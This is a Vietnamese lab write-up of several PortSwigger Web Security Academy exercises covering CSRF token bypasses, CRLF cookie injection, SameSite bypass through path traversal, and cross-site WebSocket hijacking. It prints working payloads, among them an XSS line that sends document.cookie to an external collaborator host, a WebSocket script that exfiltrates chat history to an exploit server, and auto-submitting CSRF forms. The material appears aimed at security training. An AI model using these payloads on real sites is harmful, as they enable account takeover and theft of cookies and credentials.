<img width="1207" height="743" alt="image" src="https://github.com/user-attachments/assets/10fe0bde-97e4-43aa-bb32-255bb9de6fb0" />

Trong cookie có cả cái csrfkey

<img width="1763" height="946" alt="image" src="https://github.com/user-attachments/assets/94d36b93-ae29-4a1a-b080-b47dc33caa61" />

Thử đổi riêng token csrf và csrfkey thì ko được, nhưng đổi cả token lẫn csrfkey thì được 

Vấn đề là làm sao để lấy được token của nạn nhân hoặc đưa token của mình vào. Nhìn vào cái tính năng search của bài, khi search thì cái req có chứa cookie

<img width="1553" height="622" alt="image" src="https://github.com/user-attachments/assets/46d99624-10b3-4087-b416-caa379e4f7df" />

Với cái này thì dùng loại inject đầu với payload ?search=123%3b%0d%0aSet-Cookie:%20csrfKey=h5Yivcx8d4wh2B6N1LIrqKnYHKagpeie, trong đây có đưa con trỏ về đầu bằng %0d và xuống dòng với %0a, cái này để set csrfkey cookie của nạn nhân thành cái giống với wiener

<img width="1683" height="987" alt="image" src="https://github.com/user-attachments/assets/65d47b82-d3d7-4987-82c5-2427e19f2f03" />

Tạo cái csrf PoC và sửa như này

<img width="1916" height="997" alt="image" src="https://github.com/user-attachments/assets/217ee030-7614-4ede-b0a2-8b675b877fac" />

Thử thì ko thấy solve nên tôi thêm vào cả Secure; HttpOnly vào để xem 

<img width="1557" height="633" alt="image" src="https://github.com/user-attachments/assets/aa664b86-196c-4ce4-8e80-0fac7387d24f" />

<img width="1811" height="973" alt="image" src="https://github.com/user-attachments/assets/169bfa4a-db1b-4187-a337-c9821a5bd240" />

Payload này sẽ đổi cookie của nạn nhân, cụ thể là csrfkey và token csrf, sau đó tự động đổi email 

----------------------------------------------------

<img width="1272" height="673" alt="Screenshot 2026-12-26 220303" src="https://github.com/user-attachments/assets/8dce3b4a-c005-4bec-bc9f-1ae6e432865e" />

Token csrf lặp lại ở cả cookie 

<img width="1378" height="692" alt="Screenshot 2026-12-26 220410" src="https://github.com/user-attachments/assets/4f70156b-30da-4202-ad78-c102dc440eb7" />

Tôi dùng tính năng search và inject payload `search=123%3b+Secure%3b+HttpOnly%0d%0aSet-Cookie:csrf=csrfkey%3b+SameSite=None` vào trong header

<img width="1742" height="895" alt="Screenshot 2026-12-26 220730" src="https://github.com/user-attachments/assets/fbce9459-c241-4dce-a39b-ae3b03a8f7f6" />

Đây là payload, khá giống bài trước

<img width="1725" height="560" alt="Screenshot 2026-12-26 221243" src="https://github.com/user-attachments/assets/4ce03f90-d1b3-438a-a390-234b53b1ba81" />

-----------------------------------------------

<img width="1285" height="677" alt="Screenshot 2026-12-26 221325" src="https://github.com/user-attachments/assets/b4c3037c-66b8-4b28-96c6-8fae19bcb0a3" />

Bài này có cái submit=1, khi đổi giá trị hoặc xóa thì bị báo `Parameter 'submit' is invalid`

<img width="1811" height="841" alt="Screenshot 2026-12-26 221454" src="https://github.com/user-attachments/assets/b5dfd6f0-8229-4039-8207-ff57431a3c7e" />

<img width="1563" height="807" alt="Screenshot 2026-12-26 221614" src="https://github.com/user-attachments/assets/1a977d8a-aa71-4a20-a253-0fa44cb91d46" />

Đang bí thì có gợi ý rằng phần res của req /login có cái SameSite=Strict tức là cookie chỉ được gửi khi người dùng truy cập web trực tiếp (nhập URL, bấm bookmark, hoặc điều hướng nội bộ), cookie không được gửi nếu người dùng đến từ một trang web khác (ví dụ: bấm liên kết từ Facebook, Google)

<img width="1782" height="938" alt="Screenshot 2026-12-26 221940" src="https://github.com/user-attachments/assets/c0b9ce2f-f44f-4abf-ae84-6b1bdf1c3f86" />

Nếu để ý thì khi comment 1 post bất kì, 1 lúc sau nó sẽ tự động chuyển về cái post đấy

Cái này xảy ra do req `/resources/js/commentConfirmationRedirect.js` đã đưa người dùng về post đấy sau 3s

<img width="1721" height="873" alt="Screenshot 2026-12-26 222517" src="https://github.com/user-attachments/assets/c0576b4b-94f1-46c2-b7ce-64e4cf55ad27" />

Tuy nhiên vị trí param postId rất nguy hiểm do nó lấy postId làm đường dẫn, nên có thể dùng Pathtraversal để về trang cũ

Để check thì dùng payload `postId=3/../../../../my-account` và nó đã được chuyển về my-account

<img width="1917" height="1065" alt="Screenshot 2026-12-26 222837" src="https://github.com/user-attachments/assets/5af80158-f50a-4ce0-a082-b2fd6fe7c9aa" />

Test lại với payload `/post/comment/confirmation?postId=3/../../../../my-account/change-email?email=hell%40123%26submit=1`

<img width="1917" height="1031" alt="Screenshot 2026-12-26 223058" src="https://github.com/user-attachments/assets/3a345cb1-1e07-4e8e-b5c7-32b0cc37656a" />

Tạo PoC 

<img width="1776" height="523" alt="Screenshot 2026-12-26 223723" src="https://github.com/user-attachments/assets/3fde99cc-99b8-477f-a436-7ad78b2c803d" />

------------------------------------------------

<img width="918" height="658" alt="image" src="https://github.com/user-attachments/assets/69c6b0e3-76df-42cc-85f6-ac111264e684" />

Đây là live chat

<img width="1917" height="945" alt="image" src="https://github.com/user-attachments/assets/6f9a305e-15e9-484b-b9f7-cc16fa136e87" />

Bật intercept lên và nhập payload `<img src=1 onerror='alert(1)'` vào, xảy ra xss

<img width="1917" height="993" alt="image" src="https://github.com/user-attachments/assets/36491bc2-a235-4568-8e59-aef3874ad46c" />

<img width="1883" height="1037" alt="image" src="https://github.com/user-attachments/assets/40d94944-3f3e-4868-8589-b6862d50e96a" />

Để lấy được lịch sử cuộc trò chuyện thì cần có cookie và gửi READY, cái mà xác nhận đã nối vào 

<img width="1917" height="1063" alt="image" src="https://github.com/user-attachments/assets/79000b6d-b383-4b6a-ab20-b01c91907041" />

Khả năng là cần lấy cookie của các user khác

<script>new Image().src='hwh38xbjdbsgx8s7c8ynma1g57byzond.oastify.com/?cookie=' document.cookie</script>

<img width="1917" height="986" alt="image" src="https://github.com/user-attachments/assets/01d1bdff-3703-41cc-bc75-70c1fd2c3f25" />

Khó rồi giờ cứ đẩy xss vào là hệ thống bị disconnect

Sau khi đợi 1 lúc để đẩy lại thì ko thấy hệ thống trả gì, đi đọc wup thì thấy đề bài có ghi SameSite=Strict, đây là một giá trị của thuộc tính SameSite trong cookie, giúp kiểm soát cách trình duyệt gửi cookie trong các yêu cầu cross-site

Tôi có đọc wup của 1 người khác thấy họ chén vào server 1 đoạn exploit cho phép khởi tạo WebSocket, gửi READY, mỗi khi WebSocket nhận được tin nhắn (onmessage), nội dung tin nhắn (evt.dât) được lưu vào biến message và cuối cùng gửi về server exploit

```
<script>
var webSocket = new WebSocket("wss://0ab200da04536c1280128ab5005d00e6.web-security-academy.net/chat");

webSocket.onopen = function (evt) {
webSocket.send("READY")
};

webSocket.onmessage = function (evt) {
var message = evt.data;
fetch("https://exploit-0ae1001c04626c5e80d189d30142001a.exploit-server.net/exploit?message=" + btoa(message)
);
};
</script>
```

<img width="1837" height="977" alt="image" src="https://github.com/user-attachments/assets/e5040eb9-6037-4d47-9b5e-42e32d8117f0" />

Check log được đoạn message có chứa base64

<img width="1917" height="900" alt="image" src="https://github.com/user-attachments/assets/97cba185-a974-4e91-bb89-10e70c6c6291" />

<img width="756" height="640" alt="image" src="https://github.com/user-attachments/assets/3d0e2cf1-2627-4ed5-b077-265575fbfa8f" />

Nhìn vào phần `/resources/js/chat.js ` có Access-Control-Allow-Origin nên xss để lấy cookie thì khó 

<img width="1917" height="941" alt="image" src="https://github.com/user-attachments/assets/1a71a347-3a66-4c8b-ac6e-b3918af8698f" />

Đi theo đường link này thì có 1 chỗ để login và phần username bị dính xss sau khi tôi dùng `<script>alert(window.origin)</script>`

<img width="1917" height="726" alt="image" src="https://github.com/user-attachments/assets/d2ab2307-d67e-4784-b1db-c802b50f91cd" />

Encode url mà tôi vừa exploit, sau đó đưa vào username

<img width="1917" height="656" alt="image" src="https://github.com/user-attachments/assets/ab2f274e-1d4e-4ccd-a4e6-0d631501ae1b" />

Chuyển sang method GET thì vẫn gửi được

<img width="1917" height="1078" alt="image" src="https://github.com/user-attachments/assets/4cef9338-1d58-46e6-b041-2c98e13ab3f1" />

Làm cái document.location và để đường dẫn kia vào 

<img width="1802" height="628" alt="image" src="https://github.com/user-attachments/assets/6522e10b-21aa-4108-b064-22bda292ac05" />

Check log thấy mấy đoạn base64 rồi giải mã nó ra lấy pass của carlos là xong

<img width="941" height="891" alt="image" src="https://github.com/user-attachments/assets/727559bd-3cea-4931-9bbd-5c5d6bc69488" />

<img width="1917" height="906" alt="image" src="https://github.com/user-attachments/assets/77bb5d8a-8cf2-49f7-802a-290e9735e5a9" />

---------------------------------------------------------------------

<img width="941" height="820" alt="image" src="https://github.com/user-attachments/assets/029ef32a-79dd-4551-af19-f528944198b6" />

Req khi đổi mail

<img width="1903" height="1045" alt="image" src="https://github.com/user-attachments/assets/3bc2427d-404d-44b6-be69-8bab6280acf9" />

Tạo thử 1 cái PoC thì nó trả về như này 

<img width="1917" height="755" alt="image" src="https://github.com/user-attachments/assets/fdfee260-b9bf-4294-ba42-515163b4f46b" />

```
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="https://0a8c00ac0323cd5481324370005700e4.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="hello123&#64;123" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

Nó liên quan đến cái Referrer, nếu thêm cái `<meta name="referrer" content="no-referrer">` để bỏ cái Referrer đi, điều này chứng mình là nếu xóa Referrer ở req đổi mail thì vẫn đổi được 

```
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
<meta name="referrer" content="no-referrer">
    <form action="https://0a8c00ac0323cd5481324370005700e4.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="ok3&#64;123" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

Check view thì ok rồi khả năng do lỗi nào đó nên ko solve được

---------------------------------------------------------

<img width="912" height="847" alt="image" src="https://github.com/user-attachments/assets/5cce4f73-5736-480c-bea4-fb0cc0eee814" />

Req đổi mail

<img width="1917" height="1026" alt="image" src="https://github.com/user-attachments/assets/73d878ed-f48a-4966-84d2-74ad5ed2bf79" />

Như bài trước tôi dùng PoC cũ và đưa vào exploit để xem 

<img width="1917" height="1013" alt="image" src="https://github.com/user-attachments/assets/ed287df5-c88a-46cb-a996-71ec19fab2bd" />

Dù có cả `<meta name="referrer" content="no-referrer">` nhưng vẫn bị ẩn đi, xóa thử Referrer thì ở req nó hiện ra invalid 

<img width="1917" height="896" alt="image" src="https://github.com/user-attachments/assets/3eeee34f-be21-43f1-855a-41fdd518eaec" />

Chèn cái subdomain vào trước và nó vẫn gửi được cái req `Referer: https://aka.0a4000b303bb53f8806176ca00a300e0.web-security-academy.net/my-account`

<img width="1907" height="942" alt="image" src="https://github.com/user-attachments/assets/6c7f649e-759c-4514-b45f-e99b8863c678" />

Chỉnh lại PoC, `history.pushState('', '', '/');`, lệnh này được dùng để thay đổi URL trên trình duyệt mà không tải lại trang, đổi ./ thành cái link kia là làm sạch lịch sửa trình duyệt, che giấu URL gốc, tránh bị phát hiện 

```
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
        <form action="https://0a4000b303bb53f8806176ca00a300e0.web-security-academy.net/my-account/change-email" method="POST">
            <input type="hidden" name="email" value="3ga@gmail.com">
        </form>

        <script>
            history.pushState('', '', '/?0a4000b303bb53f8806176ca00a300e0.web-security-academy.net')
            document.forms[0].submit();
        </script>
    </body>
</html>
```

Thêm cả `Referrer-Policy: unsafe-url ` với mục đích là không quan tâm đến việc trang đích có cùng hoặc khác nguồn gốc (same-origin/cross-origin)

<img width="1826" height="963" alt="image" src="https://github.com/user-attachments/assets/718c33a2-7757-4fda-9b76-4555a3053c3c" />

<img width="1917" height="1078" alt="image" src="https://github.com/user-attachments/assets/0ee885bd-086b-4599-99ee-e742b60e2c64" />
